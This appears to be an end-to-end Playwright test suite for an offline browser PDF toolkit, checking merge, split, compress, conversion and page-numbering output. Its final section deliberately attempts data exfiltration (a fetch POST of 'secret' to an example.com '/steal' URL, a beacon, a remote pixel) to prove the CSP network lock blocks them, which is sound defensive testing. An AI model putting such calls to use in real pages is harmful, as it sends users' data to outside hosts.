"""End-to-end tests: drive the real toolkit page in headless Chromium and check every output file."""
import json
import pathlib
import re
import subprocess
import sys
import zipfile

from PIL import Image
from playwright.sync_api import sync_playwright
from pypdf import PdfReader

ROOT = pathlib.Path(__file__).resolve().parent.parent
APP = (ROOT / "dist" / "Folio.html").as_uri()
FX = pathlib.Path(sys.argv[1])
OUT = pathlib.Path(sys.argv[2])
SHOTS = OUT / "shots"
OUT.mkdir(parents=True, exist_ok=True)
SHOTS.mkdir(exist_ok=True)

results = []


def check(name, cond, detail=""):
    results.append((name, bool(cond), detail))
    print(("PASS " if cond else "FAIL ") + name + (f"  [{detail}]" if detail and not cond else ""))


def fx(*names):
    return [str(FX / n) for n in names]


def page_texts(pdf):
    r = PdfReader(pdf)
    out = []
    for i in range(len(r.pages)):
        t = subprocess.run(["pdftotext", "-f", str(i + 1), "-l", str(i + 1), pdf, "-"], capture_output=True, text=True).stdout
        out.append(" ".join(t.split()))
    return out


def render(pdf, page, dpi=40):
    stem = OUT / f"r_{pathlib.Path(pdf).stem}_{page}"
    subprocess.run(["pdftoppm", "-r", str(dpi), "-f", str(page), "-l", str(page), "-png", "-singlefile", pdf, str(stem)], check=True)
    return Image.open(str(stem) + ".png").convert("RGB")


def color_at(im, fx_, fy_):
    """Average colour near a fractional position."""
    w, h = im.size
    x, y = int(fx_ * w), int(fy_ * h)
    px = [im.getpixel((min(w - 1, max(0, x + dx)), min(h - 1, max(0, y + dy)))) for dx in (-2, 0, 2) for dy in (-2, 0, 2)]
    return tuple(sum(p[i] for p in px) // len(px) for i in range(3))


def is_red(c):
    return c[0] > 170 and c[1] < 90 and c[2] < 90


def is_blue(c):
    return c[2] > 170 and c[0] < 90


def image_box(im):
    """Bounding box of non-white pixels (the photo on the page)."""
    w, h = im.size
    xs, ys = [], []
    for y in range(0, h, 2):
        for x in range(0, w, 2):
            r, g, b = im.getpixel((x, y))
            if r < 235 or g < 235 or b < 235:
                xs.append(x)
                ys.append(y)
    return min(xs), min(ys), max(xs), max(ys)


def quadrant_colors(pdf, page):
    im = render(pdf, page, 30)
    x0, y0, x1, y1 = image_box(im)
    crop = im.crop((x0, y0, x1, y1))
    q = {k: color_at(crop, *pos) for k, pos in {"tl": (.25, .25), "tr": (.75, .25), "bl": (.25, .75), "br": (.75, .75)}.items()}
    return q, crop.size


with sync_playwright() as p:
    browser = p.chromium.launch()
    ctx = browser.new_context(accept_downloads=True, viewport={"width": 1280, "height": 820})
    page = ctx.new_page()
    logs, requests = [], []
    page.on("console", lambda m: logs.append((m.type, m.text)))
    page.on("pageerror", lambda e: logs.append(("pageerror", str(e))))
    page.on("request", lambda r: requests.append(r.url))
    page.goto(APP)
    page.wait_for_selector(".nav-item")

    def tool(t):
        item = page.locator(f'.nav-item[data-tool="{t}"]')
        if item.is_visible():
            item.click()
        else:
            page.evaluate("(t) => PDFToolkit.go(t)", t)
        page.wait_for_timeout(100)

    def add(names, wait_tiles=None, sel=".tile"):
        page.set_input_files("#file-input", fx(*names))
        if wait_tiles is not None:
            page.locator(sel).nth(max(0, wait_tiles - 1)).wait_for(timeout=60000)
        page.wait_for_timeout(300)

    def wait_thumbs():
        page.wait_for_selector(".sheet:not(.loaded)", state="detached", timeout=60000)

    def save(click_sel="#primary", timeout=120000):
        with page.expect_download(timeout=timeout) as d:
            page.click(click_sel)
        dl = d.value
        path = OUT / dl.suggested_filename
        dl.save_as(path)
        page.wait_for_selector("#busy", state="hidden", timeout=timeout)
        return str(path), dl.suggested_filename

    def shot(name, dark=False):
        page.emulate_media(color_scheme="dark" if dark else "light")
        page.wait_for_timeout(250)
        page.screenshot(path=str(SHOTS / f"{name}{'-dark' if dark else ''}.png"))
        page.emulate_media(color_scheme="light")

    # ---------- Empty state ----------
    shot("00-empty")
    shot("00-empty", dark=True)

    # ---------- Merge ----------
    tool("merge")
    add(["a.pdf", "b.pdf", "photo6.jpg", "shot.png", "locked.pdf"], 5)
    wait_thumbs()
    check("merge: locked PDF is unlocked, no flatten badge", page.locator(".badge").count() == 0)
    shot("01-merge")
    shot("01-merge", dark=True)
    path, name = save()
    check("merge: file name", name == "a (merged).pdf", name)
    r = PdfReader(path)
    check("merge: 10 pages", len(r.pages) == 10, len(r.pages))
    texts = page_texts(path)
    check("merge: page order and text kept", texts[0].startswith("TOPMARK A1") and "B1" in texts[3] and "B2" in texts[4], texts[:5])
    sizes = [(round(float(pg.mediabox.width)), round(float(pg.mediabox.height)), pg.rotation) for pg in r.pages]
    check("merge: page sizes and rotation", sizes[0] == (612, 792, 0) and sizes[3] == (595, 842, 0) and sizes[4][2] == 90 and sizes[5] == (612, 792, 0) and sizes[6] == (792, 612, 0), sizes)
    q, _ = quadrant_colors(path, 6)
    check("merge: EXIF-6 photo upright (red top-right, blue bottom-left)", is_red(q["tr"]) and is_blue(q["bl"]), q)
    check("merge: locked PDF keeps its real text", texts[7].startswith("TOPMARK A1") and texts[9] != "", texts[7:])
    im = render(path, 8, 40)
    dark = sum(1 for x in range(im.size[0]) for y in range(im.size[1]) if sum(im.getpixel((x, y))) < 200)
    check("merge: locked page still shows its content", dark > 200, dark)
    subprocess.run(["pdfimages", "-f", "6", "-l", "6", "-j", path, str(OUT / "exifcheck")], check=True)
    ex = Image.open(OUT / "exifcheck-000.jpg").getexif()
    check("merge: photo location/EXIF stripped", len(ex) == 0, dict(ex))

    # Reorder by dragging the photo tile to the front, then remove one file.
    tiles = page.locator(".grid > .tile")
    src_box = tiles.nth(2).bounding_box()
    dst_box = tiles.nth(0).bounding_box()
    page.mouse.move(src_box["x"] + src_box["width"] / 2, src_box["y"] + 60)
    page.mouse.down()
    page.mouse.move(src_box["x"] + src_box["width"] / 2 - 10, src_box["y"] + 60, steps=4)
    page.mouse.move(dst_box["x"] + 20, dst_box["y"] + 60, steps=12)
    page.mouse.move(dst_box["x"] + 12, dst_box["y"] + 60, steps=4)
    page.mouse.up()
    page.wait_for_timeout(500)
    order = page.eval_on_selector_all(".grid > .tile .tile-label", "els => els.map(e => e.textContent)")
    check("merge: drag to reorder", order[0] == "photo6.jpg", order)
    tiles.nth(4).hover()
    page.locator(".grid > .tile").nth(4).locator('.tile-btn[aria-label="Remove"]').click()
    page.wait_for_timeout(200)
    check("merge: remove file", page.locator(".grid > .tile").count() == 4)
    page.click("text=Clear")

    # Password-protected PDF
    page.set_input_files("#file-input", fx("secret.pdf"))
    page.wait_for_selector("#pw-modal")
    page.fill("#pw-input", "nope")
    page.click('#pw-modal button.primary')
    page.wait_for_selector("#pw-msg:has-text(\"didn't work\")")
    check("password: wrong password message", True)
    shot("02-password")
    page.fill("#pw-input", "secret")
    page.click('#pw-modal button.primary')
    page.wait_for_selector(".grid > .tile")
    add(["a.pdf"], 2, ".grid > .tile")
    path, _ = save()
    texts = page_texts(path)
    check("password: merged after unlocking", len(texts) == 6 and texts[3].startswith("TOPMARK A1"), texts)
    page.click("text=Clear")

    # Unsupported file
    page.set_input_files("#file-input", fx("notes.docx"))
    page.wait_for_selector(".toast.warn")
    check("merge: Word file explained", "isn't a PDF yet" in page.inner_text(".toast.warn"))

    # ---------- Images to PDF ----------
    tool("images")
    add(["photo1.jpg", "photo3.jpg", "photo6.jpg", "photo8.jpg", "photo2.jpg", "pic.webp"], 6)
    wait_thumbs()
    page.locator(".grid > .tile").nth(0).hover()
    page.locator(".grid > .tile").nth(0).locator('.tile-btn[aria-label="Rotate right"]').click()
    shot("03-images")
    path, name = save()
    r = PdfReader(path)
    check("images: 6 pages", len(r.pages) == 6, len(r.pages))
    sizes = [(round(float(pg.mediabox.width)), round(float(pg.mediabox.height)), pg.rotation) for pg in r.pages]
    check("images: auto orientation + rotate button", sizes[0] == (792, 612, 90) and sizes[1] == (792, 612, 0) and sizes[2] == (612, 792, 0) and sizes[3] == (612, 792, 0) and sizes[5] == (612, 792, 0), sizes)
    expect = {2: ("br", "tl"), 3: ("tr", "bl"), 4: ("bl", "tr"), 5: ("tr", "bl")}
    for pg, (red, blue) in expect.items():
        q, sz = quadrant_colors(path, pg)
        check(f"images: page {pg} orientation correct", is_red(q[red]) and is_blue(q[blue]), (q, sz))
    q, sz = quadrant_colors(path, 1)
    check("images: rotated photo shows upright-turned (red top-right)", is_red(q["tr"]) and is_blue(q["bl"]), q)
    q, sz = quadrant_colors(path, 6)
    check("images: webp converted", q["tl"][0] > 200 and q["tl"][2] < 80, q)
    # A4, no margin, fit
    page.click('.seg button:has-text("A4")')
    page.click('.seg button:has-text("None")')
    path, _ = save()
    r = PdfReader(path)
    check("images: A4 option", round(float(r.pages[2].mediabox.width)) == 595, r.pages[2].mediabox)
    page.click('.seg button:has-text("Fit image")')
    path, _ = save()
    r = PdfReader(path)
    check("images: fit-to-image page size", [round(float(x)) for x in r.pages[1].mediabox[2:]] == [400, 300], r.pages[1].mediabox)
    page.click('.seg button:has-text("Letter")')
    page.click('.seg button:has-text("Small")')
    page.click("text=Clear")

    # ---------- Organize ----------
    tool("organize")
    add(["a.pdf", "b.pdf"], 5)
    wait_thumbs()
    t = page.locator(".grid > .tile")
    t.nth(0).hover(); t.nth(0).locator('.tile-btn[aria-label="Rotate right"]').click()
    t.nth(1).hover(); t.nth(1).locator('.tile-btn[aria-label="Delete page"]').click()
    page.wait_for_timeout(150)
    t = page.locator(".grid > .tile")
    t.nth(1).hover(); t.nth(1).locator('.tile-btn[aria-label="Delete page"]').click()
    page.wait_for_timeout(150)
    page.keyboard.press("Meta+z")
    page.wait_for_timeout(150)
    check("organize: undo restores deleted page", page.locator(".grid > .tile").count() == 4)
    t = page.locator(".grid > .tile")
    src_box, dst_box = t.nth(3).bounding_box(), t.nth(0).bounding_box()
    page.mouse.move(src_box["x"] + src_box["width"] / 2, src_box["y"] + 50)
    page.mouse.down()
    page.mouse.move(src_box["x"] + src_box["width"] / 2 - 10, src_box["y"] + 50, steps=4)
    page.mouse.move(dst_box["x"] + 16, dst_box["y"] + 50, steps=14)
    page.mouse.move(dst_box["x"] + 10, dst_box["y"] + 50, steps=4)
    page.mouse.up()
    page.wait_for_timeout(500)
    shot("04-organize")
    shot("04-organize", dark=True)
    path, name = save()
    texts = page_texts(path)
    r = PdfReader(path)
    rots = [pg.rotation for pg in r.pages]
    check("organize: order after delete/undo/drag", [re.search(r"[AB]\d", s).group() for s in texts] == ["B2", "A1", "A3", "B1"], texts)
    check("organize: rotations kept", rots == [90, 90, 0, 0], rots)
    check("organize: file name", name == "a (edited).pdf", name)
    page.click("text=Clear")

    # ---------- Split ----------
    tool("split")
    add(["a.pdf"], 3)
    wait_thumbs()
    page.locator(".grid > .tile").nth(0).click()
    page.locator(".grid > .tile").nth(2).click()
    check("split: clicking pages fills the box", page.input_value(".bar .text") == "1, 3", page.input_value(".bar .text"))
    shot("05-split")
    path, name = save()
    check("split: extract 1,3", [s.split()[1] for s in page_texts(path)] == ["A1", "A3"] and name == "a (pages 1, 3).pdf", (page_texts(path), name))
    page.fill(".bar .text", "1-9")
    check("split: bad range disables button", page.is_disabled("#primary") and "only has 3 pages" in page.inner_text(".field-error"))
    page.fill(".bar .text", "3-1")
    path, _ = save()
    check("split: reversed range", [s.split()[1] for s in page_texts(path)] == ["A3", "A2", "A1"], page_texts(path))
    page.click('.seg button:has-text("Every page")')
    path, name = save()
    z = zipfile.ZipFile(path)
    check("split: every page zip", sorted(z.namelist()) == ["a (page 01).pdf", "a (page 02).pdf", "a (page 03).pdf"], z.namelist())
    page.click('.seg button:has-text("Ranges")')
    page.fill(".bar .text", "1-2, 3")
    shot("05-split-ranges")
    path, name = save()
    z = zipfile.ZipFile(path)
    check("split: ranges zip", sorted(z.namelist()) == ["a (page 3).pdf", "a (pages 1-2).pdf"], z.namelist())
    z.extract("a (pages 1-2).pdf", OUT)
    check("split: range file has 2 pages", len(PdfReader(OUT / "a (pages 1-2).pdf").pages) == 2)
    page.click('.seg button:has-text("Every N")')
    page.fill(".bar .num", "2")
    path, name = save()
    check("split: every 2 pages", sorted(zipfile.ZipFile(path).namelist()) == ["a (part 1).pdf", "a (part 2).pdf"], name)
    page.click('.seg button:has-text("Extract")')
    page.click("text=Clear")

    # ---------- Compress ----------
    tool("compress")
    add(["scan.pdf", "scanplain.pdf", "a.pdf"], 3, ".row")
    wait_thumbs()
    with page.expect_download(timeout=240000) as d:
        page.click("#primary")
    path = OUT / d.value.suggested_filename
    d.value.save_as(path)
    page.wait_for_selector("#busy", state="hidden", timeout=240000)
    shot("06-compress")
    shot("06-compress", dark=True)
    z = zipfile.ZipFile(path)
    names = sorted(z.namelist())
    check("compress: zip has the two scans and the smaller text PDF", names == ["a (compressed).pdf", "scan (compressed).pdf", "scanplain (compressed).pdf"], names)
    z.extractall(OUT / "cmp")
    for nm, orig, word in [("scan", "scan.pdf", "SCANTEXT"), ("scanplain", "scanplain.pdf", "PLAINSCAN")]:
        cp = str(OUT / "cmp" / f"{nm} (compressed).pdf")
        before, after = (FX / orig).stat().st_size, pathlib.Path(cp).stat().st_size
        check(f"compress: {nm} much smaller", after < before * 0.4, f"{before} -> {after}")
        check(f"compress: {nm} keeps text", word in " ".join(page_texts(cp)))
        imgs = subprocess.run(["pdfimages", "-list", cp], capture_output=True, text=True).stdout.splitlines()[2:]
        widths = [int(l.split()[3]) for l in imgs]
        check(f"compress: {nm} images downsized", widths and max(widths) <= 1700, widths)
        im = render(cp, 1, 30)
        check(f"compress: {nm} renders", im.size[0] > 200)
    text_copy = OUT / "cmp" / "a (compressed).pdf"
    check("compress: small savings kept without losing text", text_copy.stat().st_size < (FX / "a.pdf").stat().st_size and page_texts(text_copy) == page_texts(FX / "a.pdf"))
    page.click("text=Flatten pages")
    page.locator(".row").nth(2).locator('[aria-label="Remove"]').click()
    page.locator(".row").nth(1).locator('[aria-label="Remove"]').click()
    path, name = save(timeout=240000)
    flat_won = "Pages flattened to images" in page.inner_text(".rows")
    check("compress: flattening only wins if smaller", pathlib.Path(path).stat().st_size <= (OUT / "cmp" / "scan (compressed).pdf").stat().st_size and
          (page_texts(path) == ["", "", ""] if flat_won else "SCANTEXT" in " ".join(page_texts(path))), pathlib.Path(path).stat().st_size)
    page.click("text=Flatten pages")
    page.click("text=Clear")

    # ---------- PDF to images ----------
    tool("toimg")
    add(["a.pdf"], 1)
    wait_thumbs()
    shot("07-toimg")
    path, name = save()
    z = zipfile.ZipFile(path)
    check("toimg: zip of 3 JPGs", sorted(z.namelist()) == ["a (page 01).jpg", "a (page 02).jpg", "a (page 03).jpg"], z.namelist())
    z.extract("a (page 01).jpg", OUT)
    check("toimg: 150 dpi size", Image.open(OUT / "a (page 01).jpg").size == (1275, 1650), Image.open(OUT / "a (page 01).jpg").size)
    page.click('.seg button:has-text("PNG")')
    page.click('.seg button:has-text("High")')
    page.fill(".bar .text", "2")
    path, name = save()
    check("toimg: single PNG at 300 dpi", name == "a (page 02).png" and Image.open(path).size == (2550, 3300), (name, Image.open(path).size))
    page.click('.seg button:has-text("JPG")')
    page.click('.seg button:has-text("Standard")')
    page.click("text=Clear")

    # ---------- Page numbers ----------
    tool("numbers")
    add(["b.pdf"], 0, ".num-sheet")
    page.wait_for_timeout(800)
    page.select_option(".bar .select", "of")
    page.wait_for_timeout(300)
    shot("08-numbers")
    shot("08-numbers", dark=True)
    path, name = save()
    texts = page_texts(path)
    check("numbers: text added", "Page 1 of 2" in texts[0] and "Page 2 of 2" in texts[1], texts)
    for pg in (1, 2):
        im = render(path, pg, 60)
        w, h = im.size
        pts = [(x, y) for x in range(w) for y in range(int(h * .85), h) if sum(im.getpixel((x, y))) < 450]
        cx = (min(p[0] for p in pts) + max(p[0] for p in pts)) / 2 / w if pts else 0
        cy = min(p[1] for p in pts) / h if pts else 0
        check(f"numbers: page {pg} number sits at visual bottom center", len(pts) > 40 and .47 < cx < .53 and cy > .9, (len(pts), round(cx, 3), round(cy, 3)))
    bbox = subprocess.run(["pdftotext", "-bbox", "-f", "2", "-l", "2", path, "-"], capture_output=True, text=True).stdout
    check("numbers: rotated page text upright", "Page" in bbox)
    page.click("text=Choose another PDF")
    page.set_input_files("#file-input", fx("unbalanced.pdf"))
    page.wait_for_timeout(900)
    page.click('.pos button[aria-label="Top right"]')
    path, name = save()
    im = render(path, 1, 50)
    w, h = im.size
    corner = im.crop((int(w * .75), 0, w, int(h * .08)))
    dark = sum(1 for x in range(corner.size[0]) for y in range(corner.size[1]) if sum(corner.getpixel((x, y))) < 450)
    check("numbers: placement ignores leftover page transforms", dark > 10, dark)
    page.click('.pos button[aria-label="Bottom center"]')
    page.select_option(".bar .select", "n")
    page.click("text=Clear")

    # ---------- Narrow window ----------
    page.set_viewport_size({"width": 700, "height": 820})
    tool("merge")
    add(["a.pdf", "photo1.jpg"], 2)
    wait_thumbs()
    shot("10-narrow")
    page.set_viewport_size({"width": 1280, "height": 820})

    # ---------- Drag and drop from Finder ----------
    page.click("text=Clear")
    data = list((FX / "b.pdf").read_bytes())
    page.evaluate("""(bytes) => {
        const dt = new DataTransfer();
        dt.items.add(new File([new Uint8Array(bytes)], 'dropped.pdf', { type: 'application/pdf' }));
        const target = document.querySelector('#content');
        for (const type of ['dragenter', 'dragover', 'drop']) {
            target.dispatchEvent(new DragEvent(type, { dataTransfer: dt, bubbles: true, cancelable: true }));
        }
    }""", data)
    page.locator(".grid > .tile").first.wait_for(timeout=20000)
    check("drop: file dropped from Finder is added", page.inner_text(".grid > .tile .tile-label") == "dropped.pdf")
    check("drop: overlay hidden after drop", page.locator("#drop-overlay").is_hidden())

    # ---------- HEIC in a browser that can't read it ----------
    (OUT / "IMG_0001.heic").write_bytes(b"\x00\x00\x00\x18ftypheic not a real photo")
    page.set_input_files("#file-input", [str(OUT / "IMG_0001.heic")])
    page.wait_for_selector(".toast.error")
    check("heic: explains Safari can read it", "Safari" in page.inner_text(".toast.error"))

    # ---------- Memory is released when files are cleared ----------
    page.click("text=Clear")
    page.wait_for_timeout(300)
    left = page.evaluate("() => window.PDFToolkit.sources.size")
    check("memory: cleared files are released", left <= 2, left)

    # ---------- Hygiene ----------
    bad = [u for u in requests if not u.startswith(("file:", "blob:", "data:"))]
    check("no network requests at all", not bad, bad[:5])
    noise = [l for l in logs if l[0] in ("error", "pageerror")]
    check("no console errors", not noise, noise[:6])
    warn = [l for l in logs if l[0] == "warning"]
    print("console warnings:", json.dumps(warn[:12], indent=1))
    # ---------- The network lock really blocks connections (deliberate attempts) ----------
    failed_reqs = []
    page.on("requestfailed", lambda r: failed_reqs.append((r.url, r.failure)))
    mark = len(logs)
    blocked = page.evaluate("""async () => {
        const out = {};
        try { await fetch('https://example.com/steal', { method: 'POST', body: 'secret' }); out.fetch = 'sent'; }
        catch (e) { out.fetch = 'blocked'; }
        try { navigator.sendBeacon('https://example.com/beacon', 'x'); } catch (e) {}
        const img = new Image();
        out.img = await new Promise(r => { img.onload = () => r('loaded'); img.onerror = () => r('blocked'); img.src = 'https://example.com/pixel.png'; });
        await new Promise(r => setTimeout(r, 300));
        return out;
    }""")
    refusals = " ".join(t for _, t in logs[mark:])
    # Chromium words CSP refusals as "Refused to connect to 'URL'" (older) or "Connecting to 'URL' violates" (newer).
    def csp_refused(url):
        return any(url in t and ("Refused" in t or "violates" in t) for _, t in logs[mark:])
    check("network lock: fetch blocked", blocked["fetch"] == "blocked" and "example.com/steal" in refusals, blocked)
    check("network lock: beacon refused by CSP", csp_refused("https://example.com/beacon"), refusals[:300])
    check("network lock: remote image refused by CSP", blocked["img"] == "blocked" and csp_refused("https://example.com/pixel.png"), blocked)
    browser.close()

failed = [r for r in results if not r[1]]
print(f"\n{len(results) - len(failed)}/{len(results)} checks passed")
sys.exit(1 if failed else 0)
